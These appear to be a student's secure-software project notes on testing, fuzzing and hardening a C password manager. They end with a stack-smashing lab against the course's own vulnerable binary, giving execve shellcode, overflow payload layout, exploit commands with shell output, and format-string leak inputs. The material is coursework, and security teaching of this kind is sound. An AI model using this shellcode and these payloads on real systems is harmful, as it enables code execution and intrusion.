# SES Project 2 — Notes

## Section 3.1 — Unit Tests and Bug Fixes in `validation.c`

### Bugs found and fixed in `pwm_is_valid_user`

**Bug 1 — Off-by-one on max length (`validation.c:23`)**

```c
// Buggy:
if (len >= PWM_MIN_USER_ID_LEN && len < PWM_MAX_USER_ID_LEN)
// Fixed:
if (len >= PWM_MIN_USER_ID_LEN && len <= PWM_MAX_USER_ID_LEN)
```

The condition used `<` instead of `<=`, so a username of exactly 10 characters (the maximum) was incorrectly rejected. Test `valid_user` exposed this: `"ruiruiruir"` (10 chars) returned `PWM_INVALID_USER_ID` instead of `PWM_OK`.

**Bug 2 — Loop starts at index 1, skipping first character (`validation.c:24`)**

```c
// Buggy:
for (i = 1; i < len; i++)
// Fixed:
for (i = 0; i < len; i++)
```

The loop started at `i=1`, leaving the first character of the username unchecked. Test `invalid_char` exposed this: `"@rui"` (invalid character `@` at index 0) returned `PWM_OK` instead of `PWM_INVALID_USER_ID`.

**Bug 3 — Character check excludes `'z'` (`validation.c:26`)**

```c
// Buggy:
if (c < 'a' || c >= 'z')
// Fixed:
if (c < 'a' || c > 'z')
```

Using `>= 'z'` caused `'z'` itself to be treated as invalid. Any username containing the letter `z` would be rejected. Added test `letter_z_valid` to expose and verify this fix.

---

### Bugs found and fixed in `pwm_is_valid_password`

**Bug 4 — Off-by-one on both length bounds (`validation.c:63-64`)**

```c
// Buggy:
if (len <= PWM_MIN_PASSWORD_LEN || len >= PWM_MAX_PASSWORD_LEN)
// Fixed:
if (len < PWM_MIN_PASSWORD_LEN || len > PWM_MAX_PASSWORD_LEN)
```

Passwords of exactly 6 or exactly 12 characters were rejected. Test `valid_pass_length6` exposed the minimum bound bug: `"Aa9za1"` (6 chars) returned `PWM_INVALID_PASSWORD`. Added test `valid_pass_length12` for the maximum bound.

**Bug 5 — Blacklist loop starts at index 1, skipping `"123"` (`validation.c:69`)**

```c
// Buggy:
for (int i = 1; i < BLACK_LIST_SIZE; i++)
// Fixed:
for (int i = 0; i < BLACK_LIST_SIZE; i++)
```

The first blacklist entry `"123"` was never checked. Test `blacklisted_pass1` exposed this: `"A123zad!"` (contains `"123"`) returned `PWM_OK` instead of `PWM_INVALID_PASSWORD`.

**Bug 6 — Loop reads past end of string (`validation.c:80`)**

```c
// Buggy:
for (int i = 0; i <= len; i++)
// Fixed:
for (int i = 0; i < len; i++)
```

Using `<= len` caused the loop to process the null terminator `'\0'`. This is both a logic error and triggers undefined behavior via AddressSanitizer. The null terminator fell through to the digit-check branch (since `'\0'` has ASCII value 0, which satisfies `c <= '9'` with the buggy OR condition).

**Bug 7 — Digit check uses `||` instead of `&&` (`validation.c:94`)**

```c
// Buggy:
if (c >= '0' || c <= '9')
// Fixed:
if (c >= '0' && c <= '9')
```

This is the most impactful bug. With `||`, almost every character satisfies the condition (e.g., `'!'` has ASCII 33, which is `<= '9'` ASCII 57, so it passes as a "digit"). This caused punctuation characters to be classified as digits, completely bypassing the punctuation counter `p`. Test `invvalid_pass_with_two_punct` exposed this: `"Aa9za1!!"` returned `PWM_OK` instead of `PWM_INVALID_PASSWORD`.

**Bug 8 — Punctuation logic is inverted (`validation.c:98-104`)**

```c
// Buggy:
if (p == 0) {
    return PWM_INVALID_PASSWORD;   // rejects the FIRST punctuation
} else {
    p = 1;                         // allows the SECOND (never reached)
}
// Fixed:
if (p == 1) {
    return PWM_INVALID_PASSWORD;   // rejects the SECOND punctuation
} else {
    p = 1;                         // records the FIRST
}
```

The condition was inverted: it returned `PWM_INVALID_PASSWORD` when `p == 0` (i.e., first punctuation found), and only set `p = 1` if `p != 0` (which can never happen on first encounter). The result was that any password with a punctuation character was rejected if the `||` bug didn't mask it first.

**Bug 9 — Returns `PWM_OK` for unrecognized characters (`validation.c:107`)**

```c
// Buggy:
else { return PWM_OK; }
// Fixed:
else { return PWM_INVALID_PASSWORD; }
```

Characters that don't match any category (not letter, digit, or valid punctuation) caused the function to return success. This allowed any arbitrary character in a password. Added test `invalid_char_in_password` using `'#'` to expose and verify this.

---

### Extra tests added for 100% branch coverage

The original provided tests were 4 per file. The tests that were already in the provided files but were **failing** (and needed code fixes) are: `invalid_char`, `valid_user` (testuser); `valid_pass_length6`, `invvalid_pass_with_two_punct`, `blacklisted_pass1` (testpass). These were fixed by correcting the bugs above.

Tests **newly added** beyond those already provided:

**`testuser.cpp` (9 added):**
- `min_length_valid` — boundary: exactly 4 chars
- `max_length_valid` — boundary: exactly 10 chars (exposed Bug 1)
- `too_long` — above max
- `invalid_char_at_start` — index 0 not checked (exposed Bug 2)
- `invalid_char_digit` — digit in username
- `invalid_char_uppercase` — uppercase in username
- `invalid_char_in_middle` — invalid char at middle position
- `letter_z_valid` — `'z'` must be accepted (exposed Bug 3)
- `all_z_valid` — all-`z` username
- `invalid_char_above_z` — `'{'` (ASCII 123) is `>= 'a'` but `> 'z'`; covers the branch where `c < 'a'` is false but `c > 'z'` is true

**`testpass.cpp` (14 added):**
- `too_short_5` — duplicate boundary check (same as `invalid_pass_length5`, added for explicitness)
- `valid_pass_length12` — boundary: exactly 12 chars (exposed Bug 4's upper bound)
- `too_long_13` — above max
- `no_lowercase` — missing required character class
- `no_uppercase` — missing required character class
- `no_digit` — missing required character class
- `invalid_char_in_password` — unknown character `'#'` (exposed Bug 9)
- `valid_with_one_punct` — single `'!'` punctuation is allowed
- `valid_with_each_punct_type` — four other valid punctuation chars (`.`, `,`, `:`, `?`)
- `blacklisted_321`, `blacklisted_abc`, `blacklisted_pass_word` — other blacklist entries
- `blacklisted_case_insensitive` — `strcasestr` matches uppercase (e.g. `"ABC"` → `"abc"`)
- `fully_valid_password` — comprehensive valid case
- `invalid_char_above_z` — `'{'` (ASCII 123) is `>= 'a'` but `> 'z'`; one test covers two uncovered branches: the `c <= 'z'` false path and the `c <= 'Z'` false path in the character loop

**Coverage result: 100% lines, 100% branches in `validation.c` (all branch outcomes taken at least once).**

### Test run output

Running `make` inside the `gtest/` directory compiles and executes both test binaries and prints coverage:

```
[==========] Running 12 tests from 1 test suite.
[----------] 12 tests from test_user
[ RUN      ] test_user.short_length          [       OK ]
[ RUN      ] test_user.invalid_char          [       OK ]
[ RUN      ] test_user.valid_user            [       OK ]
[ RUN      ] test_user.valid_user2           [       OK ]
[ RUN      ] test_user.min_length_valid      [       OK ]
[ RUN      ] test_user.too_long              [       OK ]
[ RUN      ] test_user.invalid_char_digit    [       OK ]
[ RUN      ] test_user.invalid_char_uppercase [      OK ]
[ RUN      ] test_user.invalid_char_in_middle [      OK ]
[ RUN      ] test_user.letter_z_valid        [       OK ]
[ RUN      ] test_user.all_z_valid           [       OK ]
[ RUN      ] test_user.invalid_char_above_z  [       OK ]
[  PASSED  ] 12 tests.

[==========] Running 18 tests from 1 test suite.
[----------] 18 tests from test_pass
[ RUN      ] test_pass.invalid_pass_length5     [       OK ]
[ RUN      ] test_pass.valid_pass_length6       [       OK ]
[ RUN      ] test_pass.invvalid_pass_with_two_punct [    OK ]
[ RUN      ] test_pass.blacklisted_pass1        [       OK ]
[ RUN      ] test_pass.valid_pass_length12      [       OK ]
[ RUN      ] test_pass.too_long_13              [       OK ]
[ RUN      ] test_pass.no_lowercase             [       OK ]
[ RUN      ] test_pass.no_uppercase             [       OK ]
[ RUN      ] test_pass.no_digit                 [       OK ]
[ RUN      ] test_pass.invalid_char_in_password [       OK ]
[ RUN      ] test_pass.valid_with_one_punct     [       OK ]
[ RUN      ] test_pass.valid_with_each_punct_type [     OK ]
[ RUN      ] test_pass.blacklisted_321          [       OK ]
[ RUN      ] test_pass.blacklisted_abc          [       OK ]
[ RUN      ] test_pass.blacklisted_pass_word    [       OK ]
[ RUN      ] test_pass.blacklisted_case_insensitive [   OK ]
[ RUN      ] test_pass.fully_valid_password     [       OK ]
[ RUN      ] test_pass.invalid_char_above_z     [       OK ]
[  PASSED  ] 18 tests.

File '../validation.c'
Lines executed:100.00% of 40
Branches executed:100.00% of 44
Taken at least once:100.00% of 44
```

---

## Section 3.2 — Issues reported by GCC and clang

### `commands.c` — Format string vulnerability (`commands.c:71`)

```c
// Buggy:
printf(command_args[j]);
// Fixed:
printf("%s", command_args[j]);
```

**Why it is dangerous:** If a user supplies a command argument containing format specifiers like `%s`, `%x`, or `%n`, `printf` will interpret them and read from or write to arbitrary stack memory. This is a classic format string attack. An attacker could use `%n` to write arbitrary values to memory, or `%s`/`%x` to leak stack/heap contents.

**How a crash can occur:** Supplying `%s%s%s%s%s%s%s%s` as an argument causes `printf` to consume stack values as pointers and dereference them, leading to a segfault or AddressSanitizer crash. Supplying `%n` writes to an arbitrary address.

**Fix:** Always pass user-controlled strings through `%s` format argument.

### `commands.c` — Out-of-bounds array access when command not found (`commands.c:75`)

```c
// Buggy: calls AVAILABLE_COMMANDS[i] before checking if i is valid
r = AVAILABLE_COMMANDS[i].command_func(pwm, n_args, command_args);
if (i == N_AVAILABLE_COMMANDS) { ... }

// Fixed: check first, then call
if (i == N_AVAILABLE_COMMANDS) {
    pwm_error("Unrecognized command: '%s'!", command);
    r = PWM_OPERATION_NOT_RECOGNIZED;
} else {
    r = AVAILABLE_COMMANDS[i].command_func(pwm, n_args, command_args);
}
```

**Why it is dangerous:** When an unknown command is entered, the loop exits with `i == N_AVAILABLE_COMMANDS`. The code then accesses `AVAILABLE_COMMANDS[i]` — one past the end of the array — before checking the index. This is undefined behavior and can crash the program (AddressSanitizer will report a global-buffer-overflow on this static array). A function pointer from out-of-bounds memory is then called, which can redirect execution to arbitrary code.

### `commands.c` — `gets` buffer overflow (`commands.c:260`)

```c
// Buggy:
if (gets(line) == NULL)
// Fixed:
if (fgets(line, sizeof(line), stdin) == NULL)
```

**Why it is dangerous:** `gets` has no bound on how many bytes it reads. If the user inputs more than 255 characters (the buffer size), it overwrites adjacent stack memory, corrupting the return address and enabling a stack-smashing attack (see Section 4.2). The linker itself warns about this function.

**Fix:** Replace with `fgets(line, sizeof(line), stdin)`, which enforces the buffer size. Note that `fgets` includes the `\n` in the buffer; `pwm_split_line` already handles this by stripping trailing newlines.

### `commands.c` — Off-by-one in `help_command` (`commands.c:230`)

```c
// Buggy:
while (pointer <= end_of_table)
// Fixed:
while (pointer < end_of_table)
```

`end_of_table` points one past the last valid element. Using `<=` allows `pointer` to reach `end_of_table` and dereference it, reading memory beyond the array.

### `core.c` — Double free in `pwm_alloc` (`core.c:54`)

```c
// Buggy:
if (pwm->file == NULL) {
    free(pwm);          // first free
    perror("strdup");
    pwm_error("...");
    free(pwm);          // second free — double-free!
    return PWM_MEMORY_ALLOCATION_ERROR;
}
// Fixed: removed second free(pwm)
```

**Why it is dangerous:** Freeing the same pointer twice corrupts the heap allocator's internal structures. AddressSanitizer reports this as a `heap-use-after-free`. An attacker who can trigger this path may exploit heap corruption to redirect execution.

### `core.c` — Memory leak in `pwm_free` — `pwm->file` never freed (`core.c:71`)

```c
// Buggy:
pwm_res_t pwm_free(PWM pwm) {
  // ... frees all nodes ...
  free(pwm);       // pwm->file (strdup'd string) is leaked
  return PWM_OK;
}
// Fixed: added free(pwm->file) before free(pwm)
```

**Why it is dangerous:** Every call to `pwm_init` or `pwm_open` followed by `pwm_free` leaks the filename string. In a long-running session this accumulates unboundedly. AddressSanitizer detected this at runtime on every normal session exit.

---

### `core.c` — Use-after-free in `pwm_delete` (`core.c:265`)

```c
// Buggy:
free(node->next);
node->next = node->next->next;   // reading freed memory

// Fixed:
pwm_node_t* to_free = node->next;
node->next = to_free->next;      // save pointer before freeing
free(to_free);
```

**Why it is dangerous:** After `free(node->next)`, the memory is returned to the allocator and may be immediately reused. Reading `node->next->next` from freed memory is undefined behavior. AddressSanitizer reports this as a heap-use-after-free. If exploited, an attacker could control the `next` pointer value by racing or controlling the allocator, potentially corrupting the linked list to point to attacker-controlled memory.

---

## Section 3.3 — Fuzzing

### Setup

Fuzzing was performed using `blab` (grammar-based input generation) and `radamsa` (mutation-based fuzzer), both compiled in the `fuzzing/` directory. The workflow was:

```bash
cd fuzzing
make                              # compile blab and radamsa
./gblab.sh                        # generate 10 structured inputs from grammar.blab
./gradamsa.sh inputs/blab*.txt    # mutate each blab input with radamsa
./fuzzpwm.sh inputs/*             # run pwm on all 20 inputs, detect crashes
```

The `grammar.blab` file was extended beyond the original to include `update`, `check`, `delete`, `save`, and `open` commands so that more code paths are exercised. Coverage after fuzzing reached ~91% overall line coverage.

### Extended `grammar.blab`

```
output = command_sequence

command_sequence = help_command
                   init_command
                   add_command{5}
                   update_command
                   check_command
                   delete_command
                   list_command
                   save_command
                   open_command
                   list_command
                   clear_command
                   quit_command

init_command  = "init password.txt Qses1920\n"
open_command  = "open password.txt Qses1920\n"
save_command  = "save\n"
list_command  = "list\n"
clear_command = "clear\n"
quit_command  = "quit\n"

add_command    = "add "    user " " password "\n"
update_command = "update " user " " password "\n"
delete_command = "delete " user "\n"
check_command  = "check "  user " " password "\n"

user = fixed_user | fixed_user [a-z]

fixed_user = "alice" | "bobby" | "charles" | "edward" | "ziggy" | "robot" | "linus" | "steve"

password = fixed_password | fixed_password [0-9a-zA-Z.:,!?]{1} | [0-9a-zA-Z.:,!?]{1} fixed_password

fixed_password = "Aa3456" | "Zz3456789012" | "Qses1920!" | "Hello1." | "Test12!" | "abc123Z" | "12!3456" | "SecureP1"

help_command = "help\n" | "help " ("add"|"delete"|"save"|"update"|"check"|"list"|"open"|"nop") "\n"
```

The key additions over the original were `update_command`, `check_command`, `delete_command`, `save_command`, and `open_command`, which exercise `pwm_update`, `pwm_match`, `pwm_delete`, `pwm_save`, and `pwm_open` respectively.

---

### Vulnerability 1 — Null pointer dereference in `list_command` (`commands.c`)

**Triggering input sequence:** call `list` before `init`, or call `list` after `clear`.

```
clear
list       ← crashes here
```

**Root cause:** `list_command` printed `(*pwm)->file` unconditionally before checking whether `*pwm` was NULL:

```c
// Buggy:
static pwm_res_t list_command(PWM* pwm, int n_args, char** args) {
  printf("In memory-contents for '%s'\n", (*pwm)->file);  // NULL dereference!
  pwm_res_t r = assert_state_and_args(pwm, PWM_INIT_STATE, 0, n_args);
  ...
}
```

When `*pwm` is NULL (no file opened, or cleared), `(*pwm)->file` dereferences a null pointer, causing a SIGSEGV. This was found immediately by radamsa mutating inputs: blab1, blab4, blab5, and blab9 all triggered this (4 crashes in the first fuzzing run).

**Fix:** Move the `printf` inside the `if (r == PWM_OK)` block, after the null check:

```c
// Fixed:
static pwm_res_t list_command(PWM* pwm, int n_args, char** args) {
  pwm_res_t r = assert_state_and_args(pwm, PWM_INIT_STATE, 0, n_args);
  if (r == PWM_OK) {
    printf("In memory-contents for '%s'\n", (*pwm)->file);
    ...
  }
  return r;
}
```

---

### Vulnerability 2 — Memory leak in `pwm_open` on password mismatch (`core.c`)

**Triggering input sequence:** `init` with one password, `save`, then `open` with a wrong password.

```
init password.txt Qses1920
save
open password.txt WrongPass    ← leaks memory
```

**Root cause:** In `pwm_open`, the first line of the file is read and `create_node` is called to build the admin node before the password is verified. If verification fails, the code `break`s out of the loop and calls `pwm_free`. However, since `(*pwm)->entries` is only set *after* a successful verification, the newly created node is never linked into the list and therefore never freed:

```c
// Buggy:
node = create_node(user, salt, hash);   // allocated here
if (count == 1) {
  ...
  if (memcmp(node->hash, vhash, sizeof(hash_t)) != 0) {
    r = PWM_PASSWORD_MISMATCH;
    break;                              // node leaked — not in entries list
  }
  (*pwm)->entries = node;              // never reached on mismatch
}
```

AddressSanitizer reported a 40-byte direct leak (size of `pwm_node_t`) originating from `create_node`. Radamsa found this by mutating the password field in `init` commands, creating password mismatches on subsequent `open` calls (blab4, blab7, blab8 — 3 crashes in the second run).

**Fix:** Free `node` before breaking on mismatch:

```c
// Fixed:
if (memcmp(node->hash, vhash, sizeof(hash_t)) != 0) {
  free(node);   // must free before breaking — not yet in entries list
  r = PWM_PASSWORD_MISMATCH;
  break;
}
```

---

### Result

After both fixes, the fuzzer ran 20 inputs (10 blab + 10 radamsa) with **0 crashes**.

---

## Section 4.1 — Design Vulnerabilities

### Vulnerability 1 — Admin position not verified when opening a file

**The problem:**

`pwm_open` reads the file line by line and only checks the admin password against whichever entry comes first (`count == 1`). It never verifies that the first entry's username is actually `"admin"`. An adversary with write access to the file can:

- **Reorder entries**: move admin's line to a later position and put a regular user's entry first. `pwm_open` tries to verify the admin password against that user's hash — this fails with a password mismatch. But if the attacker places their own user entry first and opens with its password, the file is accepted as valid.
- **Replace the first line**: replace the first entry entirely with a crafted entry whose password the adversary knows. `pwm_open` accepts it as valid admin verification, and the real admin is ignored.

**Fix — `pwm_open` in `core.c`:**

Added an explicit username check before password verification:

```c
if (count == 1) {
    if (strcmp(user, PWM_ADMIN_USER) != 0) {   // new: first entry must be "admin"
        free(node);
        r = PWM_FILE_CORRUPT;
        pwm_error("First entry in file is not the admin user!");
        break;
    }
    hash_t vhash;
    pwm_hash_password(node->salt, user, password, vhash);
    ...
}
```

**Verification:** opening a tampered file where admin is not the first entry now returns `PWM_FILE_CORRUPT`.

---

### Vulnerability 2 — Password hash does not include the username

**The problem:**

`pwm_hash_password` computed `MD5(salt || password)`, with no username in the input. The username in the file is plain text and is not cryptographically bound to the hash. An adversary with write access can:

1. Take any existing user entry, e.g. `alice:SSSS:HHHH`.
2. Copy the line and change only the username: `bob:SSSS:HHHH`.
3. Insert the fake line into the file.

Since the hash only covers salt + password (not username), `HHHH` is equally valid for `bob` — any `check bob <alice_password>` call succeeds. The attacker gains an account without knowing or choosing bob's password independently.

**Fix — `pwm_hash_password` in `utils.c`:**

Added the username as an input to the MD5 computation, and updated the declaration in `pwm.h`:

```c
// Old:
pwm_res_t pwm_hash_password(salt_t salt, char* password, hash_t checksum)

// Fixed:
pwm_res_t pwm_hash_password(salt_t salt, char* user, char* password, hash_t checksum) {
  MD5_CTX ctx;
  MD5Init(&ctx);
  MD5Update(&ctx, salt, sizeof(salt_t));
  MD5Update(&ctx, (unsigned char*) user, strlen(user));   // username now part of hash
  MD5Update(&ctx, (unsigned char*) password, strlen(password));
  MD5Final(checksum, &ctx);
  return PWM_OK;
}
```

All four call sites in `core.c` were updated to pass the username: `create_node_p`, `pwm_open`, `pwm_update`, and `pwm_match`. Now `MD5(salt || username || password)` ties the hash to a specific username — copying a line and changing the username produces an invalid hash.

> **Note:** existing password files saved before this fix are incompatible and must be regenerated.

---

### Vulnerability 3 — No integrity protection for the file

**The problem:**

Even with the above two fixes, an adversary with write access can still tamper freely: delete entries, add new entries (hashing a known password themselves with the right username), or corrupt the file in other ways. There is no mechanism to detect such tampering.

**Fix — HMAC-MD5 file integrity tag:**

A file-level MAC (Message Authentication Code) is computed over all entry lines and appended as the last line of the file whenever `pwm_save` runs. On `pwm_open`, the MAC is recomputed and compared; any mismatch, or the absence of a MAC line, causes `PWM_FILE_CORRUPT`.

**Key derivation:** the admin password is used directly as the HMAC key. Since only someone who knows the admin password can compute a valid MAC, an adversary with only file-write access cannot produce a forged tag after modifying the file.

**Algorithm — HMAC-MD5 (`utils.c`):**

```c
void pwm_hmac_md5(const char* key, const unsigned char* data, size_t data_len, hash_t out) {
  // Prepare 64-byte padded key
  unsigned char k_pad[64] = {0};
  size_t klen = strlen(key);
  memcpy(k_pad, key, klen);   // klen <= PWM_MAX_PASSWORD_LEN (12) << 64

  // HMAC inner and outer pads
  unsigned char ipad[64], opad[64];
  for (int i = 0; i < 64; i++) { ipad[i] = k_pad[i] ^ 0x36; opad[i] = k_pad[i] ^ 0x5c; }

  // inner = MD5(ipad || data)
  MD5_CTX ctx; unsigned char inner[16];
  MD5Init(&ctx); MD5Update(&ctx, ipad, 64); MD5Update(&ctx, data, data_len); MD5Final(inner, &ctx);

  // out = MD5(opad || inner)
  MD5Init(&ctx); MD5Update(&ctx, opad, 64); MD5Update(&ctx, inner, 16); MD5Final(out, &ctx);
}
```

**File format after `pwm_save`:**

```
admin:3ead606e:984bda8db06459caaeaad1ccc931b519
user1:a1b2c3d4:...
mac:4853408607de9d35269a4eeb4367fb2a
```

The MAC covers all `user:salt:hash\n` lines concatenated (their canonical serialization from `serialize_entries`). The `mac:` line itself is excluded from the computation.

**Changes to `struct _pwm_t` (`pwm.h`):**

The admin password is stored in the struct so `pwm_save` can compute the MAC without the caller passing the password again:

```c
struct _pwm_t {
   char* file;
   pwm_node_t* entries;
   char admin_password[PWM_MAX_PASSWORD_LEN + 1];   // used for MAC computation
};
```

`pwm_init` and `pwm_open` store the password here. `pwm_free` zeroes it before freeing.

**`pwm_open` verification (`core.c`):**

```c
// detect mac: line during parsing (does not feed it into MAC computation):
if (strncmp(line, "mac:", 4) == 0) {
    pwm_decode_hex_string(line + 4, stored_mac, sizeof(hash_t));
    mac_found = 1; continue;
}
// after loading all entries, recompute and compare:
serialize_entries(*pwm, content, sizeof(content));
pwm_hmac_md5(password, content, clen, computed_mac);
if (memcmp(computed_mac, stored_mac, sizeof(hash_t)) != 0)
    → PWM_FILE_CORRUPT
```

**Verification:**

```
# Normal round-trip:
init passfile.txt Qses1920  →  save  →  open passfile.txt Qses1920   ✓ success

# Tampered entry (admin renamed):
sed 's/admin:/attck:/' passfile.txt  →  open passfile.txt Qses1920
  PWM error! First entry in file is not the admin user!               ✓ caught by vuln-1 fix

# Tampered entry (MAC altered manually):
mac:aaaa...  →  open passfile.txt Qses1920
  PWM error! File integrity check failed — tamper detected!           ✓ MAC mismatch

# MAC line removed:
  →  open passfile.txt Qses1920
  PWM error! File has no integrity MAC — tamper detected!             ✓ missing MAC
```

> **Note:** password files saved before this fix have no `mac:` line and will be rejected as corrupt. Regenerate with `init` + `save`.

---

## Section 4.2 — Stack Smashing Challenge

The vulnerabilities preserved/restored in `ss/commands.c`:
- `gets(line)` in `pwm_interactive_session` (`char line[256]`) — the fix from 3.2 is NOT applied in the `ss/` version; `ss/Makefile` compiles from the local `ss/commands.c` which restores `gets`
- `printf(command_args[j])` — restored in `ss/commands.c` (was fixed in the main `commands.c`)

All binaries in `ss/` are compiled with protections **disabled** (no stack canaries, executable stack, no PIE), and ASLR is disabled via `./nr.sh` which calls `setarch -R`.

**`ss/Makefile` fix:** the original `Makefile` listed `sc_exec` in `PROGRAMS` but had no build rule for it, so `make clean all` would fail to rebuild it. A build rule for `sc_exec.c` was added:

```makefile
sc_exec: sc_exec.c
    $(CC) sc_exec.c $(CFLAGS) $(LDFLAGS) -o sc_exec
```

**`sc_xploit_pwm.py` fix:** the original script used `os.fdopen(sys.stdout.fileno(), 'wb')` to write in binary mode. When Python exited, cleanup code called `close(1)`, which caused a race: if the subsequent `echo "quit"` commands wrote to the pipe before pwm's first `gets()` read from it, libc would buffer all input in a single `read()`. After `execve("/bin/sh")` that libc buffer is gone, so the shell started with empty stdin and exited immediately. Fixed by using `sys.stdout.buffer.write()` + `time.sleep(0.2)` instead, which keeps fd 1 open and ensures the shell input arrives after pwm's first `gets()` completes.

---

### Vulnerability 1 — Buffer overflow via `gets` in `ss/pwm`

**The vulnerable code (`ss/commands.c`, `pwm_interactive_session`):**

```c
char line[256];
printf("%p\n", line);   // print buffer address once at startup
while (1) {
    printf("PWM command ...");
    fflush(stdout);
    gets(line);          // VULNERABLE: reads unlimited bytes into 256-byte buffer
    ...
}
```

**Stack layout** (determined by calling `dump_stack()` from inside the loop during analysis — not in the final binary):

```
offset   0 : line[256]    ← our input lands here
offset 256 : local vars   ← 32 bytes of pwm* pointer and other locals
offset 288 : saved FP     ← overwritten with 8 bytes of 'X'
offset 296 : saved RIP    ← overwritten with our target address
```

Distance from buffer start to saved FP = 288 bytes (fp_offset = 288).

**Challenge: exploiting a loop.** Unlike `hello`, `pwm_interactive_session` runs in a `while(1)` loop. The saved RIP is only used when the function returns. We must:
1. Overflow the buffer to corrupt the saved RIP.
2. Zero out the 32-byte locals zone (offsets 256–287) — this keeps the `pwm` local pointer NULL so the `quit` command succeeds.
3. Send `quit` as the next stdin line: this triggers `quit_command` (which checks `*pwm == NULL` → PWM_OK), breaks the loop, and causes the function to return.
4. The `ret` instruction pops the corrupted RIP and jumps to the shellcode. The remaining stdin (`id`, `whoami`) is still available for `/bin/sh` to read.

**Target address offset:** `gets("quit\n")` overwrites `line[0..4]` with `"quit\0"`. The NOP sled bytes at offsets 0–4 are corrupted. The return address targets `buffer + 8` (landing safely in NOP bytes 8–19), which then slides into the shellcode at byte 20.

**Shellcode** (`sc_x86_64.s` — 30 bytes):

Executes `execve("/bin/sh", ["/bin/sh", NULL], NULL)` via syscall 0x3b:

```asm
xor    %rdx, %rdx
mov    $0x68732f6e69622f2f, %rbx   ; "//bin/sh"
shr    $0x8, %rbx
push   %rbx
mov    %rsp, %rdi
push   %rax                        ; push NULL (rax = 0 from last return value)
push   %rdi
mov    %rsp, %rsi
mov    $0x3b, %al
syscall
```

**Exploit payload** (`sc_xploit_pwm.py`):

```python
buf_fill    = NOP(20) + shellcode(30) + 'X' * 206   # fill line[256]
locals_zone = b'\x00' * 32                           # zero out locals (keeps pwm=NULL)
fp_padding  = b'X' * 8                               # overwrite saved FP
ra          = pack(buffer_address + 8)               # overwrite saved RA
# Total payload: 256 + 32 + 8 + 8 = 304 bytes
```

**Executing the exploit:**

```bash
{ python3 sc_xploit_pwm.py sc_x86_64.bin 0x7fffffffd5a0 288 20; \
  echo "quit"; echo "id"; echo "whoami"; } | ./nr.sh ./pwm
```

**Result:**

```
0x7fffffffd5a0
PWM command (e.g. 'help') [1]: >> Command: '...shellcode...' [ ]
PWM error! Unrecognized command: '...'!
<< '...' -- failure (error code 4) !
PWM command (e.g. 'help') [1]: uid=1000(loading) gid=1000(loading) groups=...
loading
```

The overflow corrupts the saved RIP. The `quit` command triggers the function return. `ret` pops the corrupted RIP → NOP sled at `line[8]` → shellcode at `line[20]` → `execve("/bin/sh")` → shell executes `id` and `whoami`.

---

### Warm-up: `hello` (simpler version without the loop)

`hello.c` has the same two vulnerabilities (`gets` + `printf(name)`) but as a simple one-shot program (no loop), making the exploit mechanics clearer:

```c
char name[128];
printf("%p\n", name);   // prints exact buffer address
gets(name);             // reads unlimited bytes into 128-byte buffer
printf(name);           // format string vulnerability
```

Stack layout: buffer (128 bytes) + saved FP (8 bytes) + saved RIP (8 bytes) → fp_offset = 128.

The buffer address is printed at startup (`printf("%p\n", name)`) and varies per run. Read it from the first line of output and pass it to the exploit script. Example from one session (`0x7fffffffd660`):

```bash
ADDR=$(./nr.sh ./hello < /dev/null | head -1)   # read buffer address
{ python3 sc_xploit.py sc_x86_64.bin "$ADDR" 128 20; \
  echo "id"; echo "whoami"; } | ./nr.sh ./hello
```

```
uid=1000(loading) gid=1000(loading) ...
loading
```

---

### Vulnerability 2 — Format string information leak

**In `ss/commands.c`:**

```c
printf(command_args[j]);   // user-controlled format string
```

If an argument contains `%p.%p.%p.%p.%p.%p`, `printf` reads 6 values off the stack as pointers:

```
>> Command: 'help' [ '0x7ffff7e045c0.(nil).0x78.0x1.0x7fffffffd7f8' ]
```

This leaks stack addresses. Combined with the `gets` overflow, an attacker can:
1. First call: supply `%p.%p.%p...` as an argument to leak the actual buffer address (bypassing ASLR).
2. Second call: craft the overflow payload using the leaked address.

With `%n`, the attacker can also write arbitrary values to arbitrary stack addresses.

---

### Protection mechanisms

| Protection | How to enable | Effect on this attack |
|---|---|---|
| Stack canary | `CANARIES=1` | A random value between the buffer and the saved FP is corrupted by the overflow; the canary check aborts before the return |
| Non-executable stack (NX) | `NOXSTACK=1` | The stack page has no execute permission; jumping into shellcode on the stack causes a fault |
| PIE | `PIE=1` | The binary is at a random base address; the format string leak defeats this by leaking the actual buffer address |
| ASLR | system-level | Randomises stack/heap addresses; the `printf("%p\n", line)` at startup explicitly prints the exact buffer address, defeating ASLR for this binary |

With all protections enabled (`CANARIES=1 NOXSTACK=1 PIE=1` + ASLR), the attack requires: bypassing ASLR via an info leak, a ROP gadget chain instead of injected shellcode, and surviving the canary check — substantially harder.
